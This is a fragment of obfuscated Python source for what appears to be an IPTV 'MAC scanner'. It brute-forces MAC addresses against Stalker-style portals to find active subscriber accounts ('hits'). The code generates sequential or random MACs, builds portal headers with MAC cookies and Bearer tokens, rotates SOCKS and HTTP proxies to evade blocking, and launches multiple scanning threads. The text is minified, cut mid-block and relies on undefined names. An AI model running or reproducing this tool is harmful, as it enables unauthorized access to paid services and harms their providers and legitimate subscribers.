	else:N='\n\x1b[0;94m ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ              \x1b[0m\n Select a Proxy file by number:';dir=M+'proxy/'
	if not F.path.exists(dir):F.mkdir(dir)
	for I in F.listdir(dir):D=D+1;H=H+C(D)+'= '+I+AN
	B('combined files,\nChoose 0 if there are no files\nChoose your file for scanning!!\n\n'+H+'\n\x1b[33m '+C(D)+' Combinations found!\n    ');J=C(G(P+N+' \x1b[0m'));D=0
	for I in F.listdir(dir):
		D=D+1
		if J==C(D):E=dir+I;break
	D=0
	try:
		if not E==A:B(E)
		else:BD();B('Incorrect combo file selection..!');A_()
	except:
		if A1==A:
			if J=='0'or J==A:
				BD();K=C(BE);K=K.count(s)+1
				for L in Ad(0,K):
					O='  》'
					if U(L)<9:O='   》'
					B(C(L+1)+O+BE[L])
				T=G('\n\x1b[0;94m ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ             \x1b[0m\nSelect the Mac ID(1): ')
				if T==A:T=1
				F.system(h if F.name==f else i);Av=G('\n\x1b[0;94m ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ              \x1b[0m\nChoose the Mac combination type!\n\n\x1b[0mCascading Mac \x1b[0m=1\n\x1b[0mRandom Mac    \x1b[0m=2\n\n\x1b[0m\x1b[1mChoose 1 or (2): \x1b[0m')
				if Av==A:Av=r
				Aw=A;F.system(h if F.name==f else i);Aw=G('\n\n\x1b[0;94m ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ     \x1b[0m\nUse Mac series?\nYes =1 \nNo  =2\n\nChoose 1 or (2): ');T=BE[U(T)-1]
				if Aw==Z:A6=G('Sample='+T+'\x1b[31m5\x1b[0m\nSample='+T+'\x1b[31mFa\x1b[32m\nWrite one or two values!\x1b[0m\n\x1b[1m'+T+P)
				F.system(h if F.name==f else i);k=G('\x1b[0m\n\x1b[0;94m ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ            \x1b[0m\t\t \t\t\n of Macs to scan 300K: ')
				if k==A:k=3000000
				k=U(k);BG='xdeep'
		else:BD();B('Incorrect combo file selection...!');A_()
	if A1==A:
		if BG==A:Bn=E;A1=x(E,'r');As=A1.readlines();k=q(As)
		else:A1=Ai
	else:Bo=E;BF=x(E,'r');At=BF.readlines();Au=q(At)
BG=A
Bp()
m='0'
F.system(h if F.name==f else i)
m=G('\n\x1b[0;94m  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼              \x1b[0m\n\nHit File Details\n\n\t0= Connection Only\n\t1= Connection and Channels\n\t2= \u200b\u200bAll Details\n\t\nEnter selection(1): ')
if m==A:m=Z
F.system(h if F.name==f else i)
Cx=G('\n\x1b[0;94m  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼              \x1b[0m\nFilter expired hits from results file?\n\nYes =1\nNo  =2\n\nChoose 1 or (2): ')
BA=Cx==Z
F.system(h if F.name==f else i)
BH=G('\n\x1b[0;94m  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼              \x1b[0m\nDo you want to use proxies?\n\nYes =1\nNo  =2\n\nChoose 1 or (2): ')
if BH==Z:Bp();F.system(h if F.name==f else i);Ax=G('\n\x1b[0;94m  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼              \x1b[0m\nChoose the type of proxies you have?\n\t\n\t1 - ipVanish\n\t2 - Socks4 \n\t3 - Socks5\n\t4 - Http/Https\n\t\nProxy Type: ')
B(Au)
F.system(h if F.name==f else i)
w=G('\n\x1b[0;94m  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀᴾᴿᴱᴹᴵᵁᴹ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼               \x1b[0m\nSelect the number bots\nBots (3): ')
if w==A:w=3
AL=0
import re
Cy='(\\w{2}:\\w{2}:\\w{2}:\\w{2}:\\w{2}:\\w{2})'
Ay=0
Ab=0
Ac=0
BI=A
AM=0
import random as Y
def Cz():
	global BI,n;n+=1;global Ay,Ab,Ac
	if Av==r:
		while W:
			A=f"{T}{Y.randint(0,255):02x}:{Y.randint(0,255):02x}:{Y.randint(0,255):02x}"
			if A not in BI:BI+=' '+A;break
	else:
		if Ac>=256:Ac=0;Ab+=1
		if Ab>=256:
			if q(A6)==2:Ab=0
			Ay+=1
			if q(A6)==2:A_()
		if Ay==256:A_()
		A=f"{T}{Ay:02x}:{Ab:02x}:{Ac:02x}";Ac+=1
	if Aw==Z:
		if q(A6)==1:A=A.replace(A[:10],f"{T}{A6}")
		if q(A6)==2:A=A.replace(A[:11],f"{T}{A6}")
	A=A.replace(':100',':10').upper();return A
import sys as e
def Az(panel,mac,user_agent):
	G=panel;E=user_agent;A=mac.upper();A=urllib.parse.quote(mac);B=G
	if D==V:B=C(G)+BU
	F={A8:E,AO:J+Q+B+X,AA:AR,AP:AS+A+B5,A9:AT,AB:AU,AQ:AV}
	if D==V:F={A8:E,AO:J+Q+B+X,AA:AR,AP:AS+A+B5,A9:AT,AB:AU,AQ:AV}
	if D==V:
		if AK==Z:F={A8:E,AO:J+Q+B+X,AA:AR,AP:AS+A+CN,A9:AT,AB:AU,AQ:AV}
	return F
def o(mac,token,user_agent):
	K='Bearer ';I='Authorization';G=user_agent;F=token;A=mac.upper();A=urllib.parse.quote(mac);B=E
	if D==V:B=C(E)+BU
	H={A8:G,AO:J+Q+B+X,AA:AR,AP:AS+A+B5,A9:AT,AB:AU,AQ:AV,I:K+C(F)}
	if D==V:H={A8:G,AO:J+Q+B+X,AA:AR,AP:AS+A+B5,A9:AT,AB:AU,AQ:AV,I:K+C(F)}
	if D==V:
		if AK==Z:H={A8:G,AO:J+Q+B+X,AA:AR,AP:AS+A+CN,A9:AT,AB:AU,AQ:AV,I:K+C(F)}
	return H
def C_(ay):
	A={'jan':1,'feb':2,'mar':3,'apr':4,'may':5,'jun':6,'jul':6,'aug':8,'sep':9,'oct':10,'nov':11,'dec':12};B=ay.strip()[:3].lower()
	try:C=A[B];return C
	except:raise Bs('Not a month')
from datetime import date
def Bq(trh):D=trh;B=A;E=A;F=A;G=A;K=A;H=A;J=A;B=C(D.split(' ')[0]);E=C(D.split(', ')[0].split(' ')[1]);F=C(D.split(', ')[1]);B=C(C_(B));G=C(E)+I+C(B)+I+C(F);K=C(G);L=date(U(F),U(B),U(E));H=O.mktime(L.timetuple());J=U((H-O.time())/86400);return J
import requests as L
from requests.packages.urllib3.exceptions import InsecureRequestWarning as A0
L.packages.urllib3.disable_warnings(A0)
import logging
L.packages.urllib3.util.ssl_.DEFAULT_CIPHERS=BQ
AG=L.Session()
n=0
n=0
def D0():
	B=A;global n;n=n+1
	try:B=As[n]
	except:pass
	return B
def p():
	J='socks4://';F='socks5://'
	if BH==Z:
		global AL,AM;AM=AM+1;Cj(AM,'xdeep')
		if AM==15:AM=0
		while W:
			try:
				AL=AL+1
				if AL==Au:AL=0
				K=At[AL];E=K.replace(AN,A);B=E.split(H)[0];C=E.split(H)[1]
				if Ax==Z:G=E.split(H)[2];I=E.split(H)[3];D={g:F+G+H+I+'@'+B+H+C,y:F+G+H+I+'@'+B+H+C}
				if Ax==r:D={g:J+B+H+C,y:J+B+H+C}
				if Ax=='3':D={g:F+B+H+C,y:F+B+H+C}
				if Ax=='4':D={g:c+B+H+C,y:BR+B+H+C}
				break
			except:pass
	else:D=A
	return D
import threading as B7
def D1():
	global w,k
	if k==0:B('\x1b[1;31m[Error] No MAC addresses to scan. Please check your combo file or settings.\x1b[0m');e.exit(1)
	if U(w)<=0:B('\x1b[1;31m[Error] Invalid bot count. Setting default to 3.\x1b[0m');w=3
	B('\x1b[1;32m[Info] Forcing scan to start...\x1b[0m')
	try:
		for D in Ad(U(w)):A=B7.Thread(target=Cr);A.start()
	except N as C:B(f"[1;31m[Error] Unable to start scan: {C}[0m")
L
D1()